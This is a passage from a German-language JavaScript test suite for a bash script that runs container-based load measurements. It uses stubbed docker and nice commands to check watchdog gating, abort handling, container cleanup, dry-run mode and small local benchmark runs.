    if [ "$nm" = vm-saat ]; then for ((i = 1; i <= $#; i++)); do if [ "\${!i}" = --out ]; then j=$((i + 1)); mkdir -p "${basis}/saat/$(basename "\${!j}")/data"; fi; done; fi
    if [ -x "${d}/hook-run-$nm" ]; then exec "${d}/hook-run-$nm"; fi
    if [ "\${FEHLER_LAST:-0}" = 1 ] && [ "$nm" = vm-last ]; then exit 3; fi
    if [ "$nm" = vm-probe ]; then
      v="memory.max=$(( \${mem%m} * 1048576 ))
memory.swap.max=0
cpu.max=$(awk -v c="$cpus" 'BEGIN { printf "%d 100000", c * 100000 }')
cpu.weight=1
cpuset.cpus.effective=4-5
pids.max=256
io.max=254:0 rbps=62914560 wbps=31457280 riops=max wiops=max"
      if [ -n "\${ABWEICHUNG:-}" ]; then v=$(printf '%s\\n' "$v" | sed "s/^\${ABWEICHUNG}=.*/\${ABWEICHUNG}=999/"); fi
      printf '%s\\nuid=1000\\nnode=v22.0.0\\ntimeout-ok\\nok\\n' "$v"
    fi
    exit 0;;
esac
exit 0
`);
    chmodSync(dock, 0o755);
    /* nice-Attrappe: führt optional hook-nice aus (z. B. Abbruch während der Kopie), sonst nice -n 19 CMD */
    writeFileSync(path.join(bin, "nice"), `#!/usr/bin/env bash\nif [ -x "${d}/hook-nice" ]; then exec "${d}/hook-nice"; fi\nshift 2\nexec "$@"\n`);
    chmodSync(path.join(bin, "nice"), 0o755);
    const erg = (n) => path.join(basis, "ergebnisse", n);
    const env = (extra = {}) => ({ PATH: `${bin}:${process.env.PATH}`, VM_DOCKER: dock, CENTRIC_VM_BASIS: basis, CENTRIC_VM_BILD: BILD, VM_PRUEF_TAKT: "0.3", FEHLER_LAST: process.env.FEHLER_LAST || "0", ...extra });
    const lauf = (a, extra) => spawnSync("bash", [ABLAUF, ...a], { encoding: "utf8", env: env(extra), timeout: 60000 });
    const starte = (a, extra) => { const p = spawn("bash", [ABLAUF, ...a], { env: env(extra), stdio: ["ignore", "pipe", "pipe"] }); lebende.push(p); p.aus = ""; p.fehl = ""; p.stdout.on("data", (x) => { p.aus += x; }); p.stderr.on("data", (x) => { p.fehl += x; }); return p; };
    const hook = (datei, text) => { writeFileSync(path.join(d, datei), `#!/usr/bin/env bash\n${text}\n`); chmodSync(path.join(d, datei), 0o755); };
    /* Eine lebende „Wache“: Prozess mit wache.sh im Namen, der den Status laufend erneuert. */
    const wache = () => {
      writeFileSync(erg("wache.status"), `ok ${Math.floor(Date.now() / 1000)}\n`);
      const p = spawn("bash", ["-c", 'while :; do echo "ok $(date +%s)" > "$1/ergebnisse/.s.tmp" && mv "$1/ergebnisse/.s.tmp" "$1/ergebnisse/wache.status"; sleep 0.5; done', "wache.sh", basis], { stdio: "ignore" });
      lebende.push(p); writeFileSync(erg("wache.pid"), String(p.pid));
      return p;
    };
    return { d, basis, erg, lauf, starte, hook, wache, da: (n, etikett = "1") => writeFileSync(path.join(d, `da-${n}`), etikett),
      calls: () => (existsSync(aufrufe) ? readFileSync(aufrufe, "utf8").split("\n").filter(Boolean) : []),
      runs: () => (existsSync(aufrufe) ? readFileSync(aufrufe, "utf8").split("\n").filter((c) => c.startsWith("run ")) : []) };
  }

  it("verweigert ohne frische, lebende Wache, ohne Saat und nach Abbruch (messen)", () => {
    const u = umgebung();
    let r = u.lauf(["messen", N]);
    expect(r.status).toBe(2); expect(r.stderr).toMatch(/Wache/);
    writeFileSync(u.erg("wache.status"), `ok ${Math.floor(Date.now() / 1000) - 60}\n`);
    r = u.lauf(["messen", N]); expect(r.status).toBe(2); expect(r.stderr).toMatch(/abgelaufen|Wache/);
    const w = u.wache();
    writeFileSync(u.erg("ABBRUCH"), "x\n");
    r = u.lauf(["messen", N]); expect(r.status).toBe(2); expect(r.stderr).toMatch(/abgebrochen/);
    rmSync(u.erg("ABBRUCH"));
    rmSync(path.join(u.basis, "saat", N), { recursive: true });
    r = u.lauf(["messen", N]); expect(r.status).toBe(2); expect(r.stderr).toMatch(/Saat fehlt/);
    expect(u.runs()).toEqual([]);
    w.kill("SIGKILL");
  });
  it("verweigert bei frischem Status, aber toter Wache (kein Prozess wache.sh hinter wache.pid)", () => {
    const u = umgebung();
    writeFileSync(u.erg("wache.status"), `ok ${Math.floor(Date.now() / 1000)}\n`);
    writeFileSync(u.erg("wache.pid"), "4000001\n");
    for (const a of [["messen", N], ["saat", N], ["probe"]]) { const r = u.lauf(a); expect(r.status, a.join(" ")).toBe(2); expect(r.stderr, a.join(" ")).toMatch(/Wache/); }
    writeFileSync(u.erg("wache.pid"), `${process.pid}\n`);   // lebt, ist aber keine Wache
    const r = u.lauf(["saat", N]); expect(r.status).toBe(2); expect(r.stderr).toMatch(/Wache/);
    expect(u.runs()).toEqual([]);
  });
  it("saat und probe starten ohne Wache nichts (H2); werkzeug ebenso", () => {
    const u = umgebung("e1-werkzeuge-gross");
    for (const a of [["saat", "e1-werkzeuge-gross"], ["probe"], ["werkzeug", "e1-werkzeuge-gross"]]) { const r = u.lauf(a); expect(r.status, a.join(" ")).toBe(2); expect(r.stderr).toMatch(/Wache/); }
    expect(u.runs()).toEqual([]);
    const w = u.wache();
    const r = u.lauf(["saat", "e1-werkzeuge-gross"]);
    expect(r.status, r.stderr).toBe(0);
    expect(u.runs().length).toBe(1);
    w.kill("SIGKILL");
  });
  it("startet Server vor Last, stoppt und entfernt den Server, räumt lauf/ auf und meldet Fehler der Last", () => {
    const u = umgebung();
    const w = u.wache();
    const r = u.lauf(["messen", N]);
    expect(r.status, r.stderr).toBe(0);
    const c = u.calls();
    const i = (muster) => c.findIndex((x) => muster.test(x));
    expect(i(/^run -d --name vm-server/)).toBeGreaterThanOrEqual(0);
    expect(i(/^run --rm --name vm-last/)).toBeGreaterThan(i(/^run -d --name vm-server/));
    expect(i(/^stop -t 20 vm-server/)).toBeGreaterThan(i(/^run --rm --name vm-last/));
    expect(i(/^rm vm-server/)).toBeGreaterThan(i(/^stop -t 20 vm-server/));
    expect(existsSync(path.join(u.basis, "lauf"))).toBe(false);
    expect(existsSync(path.join(u.basis, "saat", N))).toBe(true);
    expect(existsSync(u.erg(`${N}.host.txt`))).toBe(true);
    process.env.FEHLER_LAST = "1";
    try {
      const u2 = umgebung();
      const w2 = u2.wache();
      const r2 = u2.lauf(["messen", N]);
      expect(r2.status).toBe(3);
      expect(u2.calls().some((x) => /^stop -t 20 vm-server/.test(x))).toBe(true);
      expect(existsSync(path.join(u2.basis, "lauf"))).toBe(false);
      w2.kill("SIGKILL");
    } finally { delete process.env.FEHLER_LAST; }
    w.kill("SIGKILL");
  });
  it("prüft die Wache vor jedem docker run: ABBRUCH nach dem Start des Servers verhindert den Lastlauf (H1)", () => {
    const u = umgebung();
    const w = u.wache();
    u.da("vm-server");
    u.hook("hook-run-vm-server", `echo x > "${u.erg("ABBRUCH")}"; exit 0`);
    const r = u.lauf(["messen", N]);
    expect(r.status).not.toBe(0);
    expect(u.runs().filter((c) => c.includes("vm-last"))).toEqual([]);
    expect(u.calls().some((c) => c.startsWith("rm -f vm-server"))).toBe(true);
    expect(existsSync(path.join(u.basis, "lauf"))).toBe(false);
    w.kill("SIGKILL");
  });
  it("Abbruch der Wache WÄHREND der Kopie beendet die Messung, bevor ein Container startet (H1)", () => {
    const u = umgebung();
    const w = u.wache();
    u.da("vm-server");
    u.hook("hook-nice", `echo x > "${u.erg("ABBRUCH")}"; echo "abbruch $(date +%s)" > "${u.erg("wache.status")}"; exec sleep 30`);
    const t0 = Date.now();
    const r = u.lauf(["messen", N]);
    expect(Date.now() - t0).toBeLessThan(20000);
    expect(r.status).not.toBe(0);
    expect(u.runs()).toEqual([]);
    expect(u.calls().some((c) => c.startsWith("rm -f vm-"))).toBe(true);
    expect(existsSync(path.join(u.basis, "lauf"))).toBe(false);
    w.kill("SIGKILL");
  }, 40000);
  it("Tod der Wache WÄHREND der Kopie beendet die Messung (H1)", () => {
    const u = umgebung();
    const w = u.wache();
    u.hook("hook-nice", `kill -KILL "$(cat "${u.erg("wache.pid")}")"; exec sleep 30`);
    const t0 = Date.now();
    const r = u.lauf(["messen", N]);
    expect(Date.now() - t0).toBeLessThan(20000);
    expect(r.status).not.toBe(0);
    expect(u.runs()).toEqual([]);
    w.kill("SIGKILL");
  }, 40000);
  it("Abbruch der Wache während der Saat stoppt den laufenden Saatcontainer (H2)", () => {
    const u = umgebung();
    const w = u.wache();
    u.da("vm-saat");
    u.hook("hook-run-vm-saat", `echo x > "${u.erg("ABBRUCH")}"; exec sleep 30`);
    const t0 = Date.now();
    const r = u.lauf(["saat", N]);
    expect(Date.now() - t0).toBeLessThan(20000);
    expect(r.status).not.toBe(0);
    expect(u.calls().some((c) => c.startsWith("rm -f vm-saat"))).toBe(true);
    w.kill("SIGKILL");
  }, 40000);
  it("Abbruch des Skripts (ssh-Abbruch, TERM) entfernt die Messcontainer und lauf/ (M7)", async () => {
    const u = umgebung();
    const w = u.wache();
    u.da("vm-server"); u.da("vm-last");
    u.hook("hook-run-vm-last", `echo gestartet > "${path.join(u.d, "last-gestartet")}"; exec sleep 30`);
    const p = u.starte(["messen", N]);
    expect(await bis(() => existsSync(path.join(u.d, "last-gestartet")))).toBe(true);
    p.kill("SIGTERM");
    expect(await beendetIn(p, 10000), p.fehl).toBe(true);
    expect(u.calls().some((c) => /^rm -f .*vm-server/.test(c))).toBe(true);
    expect(existsSync(path.join(u.basis, "lauf"))).toBe(false);
    w.kill("SIGKILL");
  }, 40000);
  it("lässt keine zweite Messung gleichzeitig zu", async () => {
    const u = umgebung();
    const w = u.wache();
    u.hook("hook-run-vm-saat", `echo gestartet > "${path.join(u.d, "saat-gestartet")}"; exec sleep 5`);
    const p = u.starte(["saat", N]);
    expect(await bis(() => existsSync(path.join(u.d, "saat-gestartet")))).toBe(true);
    const r = u.lauf(["saat", N]);
    expect(r.status, r.stderr).toBe(2);
    expect(r.stderr).toMatch(/läuft schon|gleichzeitig/);
    p.kill("SIGTERM"); await beendetIn(p, 10000);
    w.kill("SIGKILL");
  }, 40000);

  it("R1: vorpruefung läuft auf einem sauberen Server (fehlende Container = Exit 1 wie beim echten docker) bis zum Ende durch", () => {
    const blk = readdirSync("/dev").find((n) => /^loop\d+$/.test(n));
    if (!blk) return;   // ohne Blockgerät kann `test -b` hier nicht erfüllt werden
    const u = umgebung();
    mkdirSync(path.join(u.basis, "kit"));
    writeFileSync(path.join(u.basis, "kit", "x"), "x\n");
    writeFileSync(path.join(u.basis, "kit", "SHA256SUMS"), execFileSync("sha256sum", ["x"], { cwd: path.join(u.basis, "kit"), encoding: "utf8" }));
    const r = u.lauf(["vorpruefung"], { CENTRIC_VM_BLOCKDEV: `/dev/${blk}` });
    expect(r.status, r.stderr).toBe(0);
    expect(u.calls().filter((c) => c.startsWith("inspect --type container")).length).toBeGreaterThanOrEqual(1);
    expect(r.stdout).toMatch(/x: OK|OK/);   // sha256sum -c lief nach der Containerprüfung noch
  });
  it("Vorprüfung gibt die Container-ID der Produktion aus (Schritt 13 vergleicht sie)", () => {
    const t = trocken("vorpruefung");
    expect(t).toMatch(/inspect --format '\{\{\.Id\}\} \{\{\.Name\}\}[^\n]*centric-dp-web\n/);
  });
  it("R9: schlägt docker inspect beim Entfernen insgesamt fehl, kommt eine Meldung und Exit 1 statt Schweigen", () => {
    const u = umgebung();
    const r = u.lauf(["aufraeumen"], { INSPECT_FEHLER: "1" });
    expect(r.status).toBe(1);
    expect(r.stderr).toMatch(/docker inspect fehlgeschlagen/);
    expect(u.calls().some((c) => c.startsWith("rm "))).toBe(false);
  });
  it("R5: stirbt der Hauptprozess (kill -9), räumt der Hilfsprozess selbst auf und endet; kein TERM an eine alte PID", async () => {
    const u = umgebung();
    const w = u.wache();
    u.da("vm-server"); u.da("vm-last");
    u.hook("hook-run-vm-last", `echo $$ > "${path.join(u.d, "last.pid")}"; exec sleep 60`);
    const p = u.starte(["messen", N]);
    expect(await bis(() => existsSync(path.join(u.d, "last.pid")))).toBe(true);
    p.kill("SIGKILL");
    expect(await bis(() => u.calls().some((c) => /^rm -f .*vm-server/.test(c)), 10000), u.calls().join("\n")).toBe(true);
    /* Der Hilfsprozess entfernt ERST die Container (Aufruf wird protokolliert) und DANN lauf/: Zwischen beidem liegt ein Zeitfenster, das unter Last
       mehrere Zehntelsekunden dauert (nachgewiesen: unter Konkurrenz um einen Kern war lauf/ unmittelbar nach dem protokollierten Aufruf noch da).
       Deshalb wird begrenzt auf das Ende gewartet, nicht der Zustand im Augenblick des Protokolleintrags geprüft; die Aussage („lauf/ verschwindet
       von selbst“) bleibt, ein dauerhaft vorhandenes lauf/ bleibt rot. */
    expect(await bis(() => !existsSync(path.join(u.basis, "lauf")), 10000), "lauf/ wurde vom Hilfsprozess nicht entfernt").toBe(true);
    /* der Hilfsprozess ist danach beendet: keine weiteren docker-Aufrufe */
    await warte(1000);
    const n = u.calls().length;
    await warte(1200);
    expect(u.calls().length).toBe(n);
    try { process.kill(Number(readFileSync(path.join(u.d, "last.pid"), "utf8")), "SIGKILL"); } catch { /* beendet */ }
    w.kill("SIGKILL");
  }, 40000);
  it("R7: die Saat entsteht unter einem Temp-Namen und wird erst am Ende umbenannt; ein Abbruch hinterlässt keinen Teilstand", async () => {
    const u = umgebung(N, { saat: false });
    const w = u.wache();
    const r = u.lauf(["saat", N]);
    expect(r.status, r.stderr).toBe(0);
    expect(existsSync(path.join(u.basis, "saat", N, "data"))).toBe(true);
    expect(existsSync(path.join(u.basis, "saat", `${N}.neu`))).toBe(false);
    const run = u.runs()[0];
    expect(run).toMatch(new RegExp(`--out /messdaten/${N}\\.neu `));
    /* Abbruch mitten in der Saat */
    const v = umgebung(N, { saat: false });
    const w2 = v.wache();
    v.da("vm-saat");
    v.hook("hook-run-vm-saat", `mkdir -p "${path.join(v.basis, "saat", `${N}.neu`, "data")}"; echo x > "${v.erg("ABBRUCH")}"; exec sleep 30`);
    const t0 = Date.now();
    const r2 = v.lauf(["saat", N]);
    expect(Date.now() - t0).toBeLessThan(25000);
    expect(r2.status).not.toBe(0);
    expect(existsSync(path.join(v.basis, "saat", N))).toBe(false);
    expect(existsSync(path.join(v.basis, "saat", `${N}.neu`))).toBe(false);
    w.kill("SIGKILL"); w2.kill("SIGKILL");
  }, 60000);
  it("R7: eine vorhandene Saat bleibt bei einer abgebrochenen Neuerzeugung erhalten", () => {
    const u = umgebung();   // saat/N existiert
    const w = u.wache();
    u.da("vm-saat");
    u.hook("hook-run-vm-saat", `echo x > "${u.erg("ABBRUCH")}"; exec sleep 30`);
    const r = u.lauf(["saat", N]);
    expect(r.status).not.toBe(0);
    expect(existsSync(path.join(u.basis, "saat", N, "tokens.json"))).toBe(true);
    w.kill("SIGKILL");
  }, 40000);
  it("ein leer gelesener Status (nicht-atomarer Schreiber) führt nicht zu einem falschen Abbruchgrund: einmal wiederholen", () => {
    const u = umgebung();
    const w = u.wache();
    writeFileSync(u.erg("ABBRUCH"), "x\n");
    writeFileSync(u.erg(".s.tmp"), "");
    const r = u.lauf(["messen", N]);
    expect(r.stderr).toMatch(/abgebrochen/);
    w.kill("SIGKILL");
  });

  it("probe: liest und vergleicht die Grenzen aller Messcontainer; weicht eine ab, Abbruch", () => {
    const u = umgebung();
    const w = u.wache();
    const r = u.lauf(["probe"]);
    expect(r.status, r.stderr).toBe(0);
    const runs = u.runs();
    expect(runs.length).toBe(4);   // Server, Last, Saat, Werkzeug mit je eigenen Grenzen
    for (const [mem, cpus] of [["512m", "1.5"], ["256m", "0.5"], ["1536m", "1"], ["512m", "1"]]) expect(runs.some((c) => c.includes(`--memory ${mem} `) && c.includes(`--cpus ${cpus} `)), `${mem}/${cpus}`).toBe(true);
    for (const f of ["memory.max", "memory.swap.max", "cpu.max", "cpu.weight", "cpuset.cpus.effective", "pids.max", "io.max"]) {
      const r2 = u.lauf(["probe"], { ABWEICHUNG: f });
      expect(r2.status, f).not.toBe(0);
      expect(r2.stderr, f).toMatch(new RegExp(`${f.replace(/\./g, "\\.")}`));
    }
    w.kill("SIGKILL");
  });

  it("--trocken wird an jeder Stelle erkannt und führt nie etwas aus; unbekannte Zusatzargumente werden abgelehnt (N1)", () => {
    const u = umgebung();
    for (const a of [["aufraeumen", "--trocken"], ["vorpruefung", "--trocken"], ["rueckbau", "--trocken"], ["probe", "--trocken"], ["messen", N, "--trocken"], ["--trocken", "saat", N], ["wache-stop", "--trocken"], ["abgeholt", "--trocken"]]) {
      const r = u.lauf(a);
      expect(r.status, `${a.join(" ")}: ${r.stderr}`).toBe(0);
      expect(r.stdout, a.join(" ")).toMatch(/^\$ /m);
    }
    expect(u.calls()).toEqual([]);
    expect(existsSync(u.basis)).toBe(true);
    for (const a of [["aufraeumen", "x"], ["vorpruefung", "extra"], ["saat", N, "extra"], ["messen"], ["plan", "x"], ["aufraeumen", "--echt"], ["rueckbau", "--trocken", "x"]]) {
      const r = u.lauf(a);
      expect(r.status, a.join(" ")).toBe(2);
    }
    expect(u.calls()).toEqual([]);
  });
  it("aufraeumen entfernt nur Container mit Messetikett; fehlende sind kein Fehler; ein Fremdcontainer gleichen Namens bleibt (N2)", () => {
    let u = umgebung();
    expect(u.lauf(["aufraeumen"]).status).toBe(0);
    expect(u.calls().some((c) => c.startsWith("rm "))).toBe(false);
    u = umgebung();
    u.da("vm-saat"); u.da("vm-server", "");
    const r = u.lauf(["aufraeumen"]);
    expect(r.status).toBe(1);
    expect(r.stderr).toMatch(/vm-server.*Etikett|Etikett.*vm-server/);
    expect(u.calls().filter((c) => c.startsWith("rm "))).toEqual(["rm -f vm-saat"]);
  });
  it("vorpruefung weigert sich bei vorhandenen Containern mit festen Messnamen, auch ohne Etikett (N2)", () => {
    const u = umgebung();
    u.da("vm-last", "");
    const r = u.lauf(["vorpruefung"]);
    expect(r.status, r.stderr).toBe(2);
    expect(r.stderr).toMatch(/vm-last/);
  });
  it("rueckbau löscht ergebnisse/ erst nach der Abholbestätigung (N4)", () => {
    const u = umgebung();
    writeFileSync(u.erg("b1.jsonl"), "{}\n");
    let r = u.lauf(["rueckbau"]);
    expect(r.status, r.stderr).toBe(2);
    expect(r.stderr).toMatch(/abgeholt/);
    expect(existsSync(u.erg("b1.jsonl"))).toBe(true);
    expect(u.calls().some((c) => c.startsWith("rm ") || c.startsWith("image"))).toBe(false);
    r = u.lauf(["abgeholt"]);
    expect(r.status, r.stderr).toBe(0);
    expect(existsSync(u.erg(".abgeholt"))).toBe(true);
    r = u.lauf(["rueckbau"]);
    expect(r.status, r.stderr).toBe(0);
    expect(existsSync(u.basis)).toBe(false);
    expect(u.calls().some((c) => c === `image rm ${BILD}`)).toBe(true);
  });
  it("wache-start verweigert bei laufender Wache und bei ungeklärtem ABBRUCH; abbruch-quittieren hebt den Befund auf, ohne ihn zu löschen (N3)", () => {
    const u = umgebung();
    const w = u.wache();
    let r = u.lauf(["wache-start"]);
    expect(r.status, r.stderr).toBe(2);
    expect(r.stderr).toMatch(/läuft schon/);
    w.kill("SIGKILL");
    writeFileSync(u.erg("wache.pid"), "4000001\n");
    writeFileSync(u.erg("ABBRUCH"), "früher\n");
    r = u.lauf(["wache-start"]);
    expect(r.status, r.stderr).toBe(2);
    expect(r.stderr).toMatch(/ABBRUCH/);
    r = u.lauf(["abbruch-quittieren"]);
    expect(r.status, r.stderr).toBe(0);
    expect(existsSync(u.erg("ABBRUCH"))).toBe(false);
    expect(readdirSync(path.join(u.basis, "ergebnisse")).some((n) => /^ABBRUCH\./.test(n))).toBe(true);
  });
  it("wache-stop beendet nur einen Prozess, dessen /proc/<pid>/cmdline wache.sh enthält (M39)", async () => {
    const u = umgebung();
    const fremd = spawn("sleep", ["100"], { stdio: "ignore" }); lebende.push(fremd);
    writeFileSync(u.erg("wache.pid"), `${fremd.pid}\n`);
    let r = u.lauf(["wache-stop"]);
    expect(r.stdout).toMatch(/keine Wache/);
    await warte(300);
    expect(fremd.exitCode).toBe(null); expect(fremd.signalCode).toBe(null);
    const w = u.wache();
    r = u.lauf(["wache-stop"]);
    expect(r.status, r.stderr).toBe(0);
    expect(await beendetIn(w, 5000)).toBe(true);
    fremd.kill("SIGKILL");
  });
});

/* -------------------------------------------------- lokaler Trockenlauf mit echtem Server */
const freierPort = () => new Promise((ok) => { const s = net.createServer(); s.listen(0, "127.0.0.1", () => { const p = s.address().port; s.close(() => ok(p)); }); });
describe("lokaler Trockenlauf (synthetisch, klein)", () => {
  const lokal = async (name, extra = []) => {
    const port = await freierPort();
    const ausgabe = path.join(tmp, `${name}.jsonl`);
    const r = spawnSync(process.execPath, [path.join(sk, "lokal.mjs"), "--messung", name, "--klein", "--port", String(port), "--wurzel", path.join(tmp, `w-${name}`), "--ausgabe", ausgabe, ...extra],
      { encoding: "utf8", cwd: wurzel, timeout: 150000 });
    const zeilen = existsSync(ausgabe) ? readFileSync(ausgabe, "utf8").split("\n").filter(Boolean).map((z) => JSON.parse(z)) : [];
    return { r, zeilen };
  };
  it("start und ruhe: Server meldet sich, /gesund antwortet im Leerlauf immer mit 200", async () => {
    const { r, zeilen } = await lokal("a1-start-klein");
    expect(r.status, r.stderr).toBe(0);
    expect(zeilen.map((z) => z.profil)).toEqual(["start", "ruhe"]);
    expect(zeilen[0].gesund).toBe(true);
    expect(zeilen[1].gesund.nicht200).toBe(0);
    expect(zeilen[1].gesund.n).toBeGreaterThan(5);
  }, 160000);
  it("stempeln: alle gemeldeten Stempel stehen im Bestand, nichts falsch gemeldet", async () => {
    const { r, zeilen } = await lokal("b3-stempeln-gross");
    expect(r.status, r.stderr).toBe(0);
    const l = zeilen[0].laeufe[0];
    expect(l.falscherErfolg).toBe(0);
    expect(l.gespeichert).toBe(l.status["200"]);
    expect(l.gespeichert).toBeGreaterThan(0);
  }, 160000);
  it("lesen, plan, abschluss (drei Zustände), gemischt: laufen durch und liefern Kennzahlen", async () => {
    for (const [name, pruefen] of [
      ["b1-lesen-gross", (z) => { expect(z.stufen.length).toBe(3); expect(z.stufen[0].status["200"]).toBeGreaterThan(0); }],
      ["b2-plan-gross", (z) => { expect(z.einzeln.status["200"]).toBe(20); expect(z.gleichzeitig.n).toBeGreaterThan(0); }],
      ["b4-abschliessen-gross", (z) => { expect(z.status["200"]).toBe(1); }],
      ["b5-wiederoeffnen-gross", (z) => { expect(z.status["200"]).toBe(1); }],
      ["b6-korrektur-verwerfen-gross", (z) => { expect(z.status["200"]).toBe(1); }],
      ["b7-gemischt-gross", (z) => { expect(z.stufen.length).toBe(5); expect(z.stufen[0].jeArt.lesen.n).toBeGreaterThan(0); }],
    ]) {
      const { r, zeilen } = await lokal(name);
      expect(r.status, `${name}: ${r.stderr}`).toBe(0);
      expect(zeilen.length, name).toBeGreaterThan(0);
      pruefen(zeilen[0]);
    }
  }, 400000);
  it("widerruf: Widerrufbücher mit Einträgen werden gesät, der Server startet und bleibt ansprechbar", async () => {
    const { r, zeilen } = await lokal("d1-widerruf-10000");
    expect(r.status, r.stderr).toBe(0);
    expect(zeilen.map((z) => z.profil)).toEqual(["start", "widerruf"]);
    expect(zeilen[1].gesund.n).toBeGreaterThan(10);
    const saat = JSON.parse(readFileSync(path.join(tmp, "w-d1-widerruf-10000", "saat", "tokens.json"), "utf8"));
    expect(saat.meta.buch).toBe(2000);
    const buch = JSON.parse(readFileSync(path.join(tmp, "w-d1-widerruf-10000", "saat", "zustand", "zugang-widerrufe.json"), "utf8"));
    expect(Object.keys(buch.eintraege).length).toBe(2000);
  }, 160000);
});
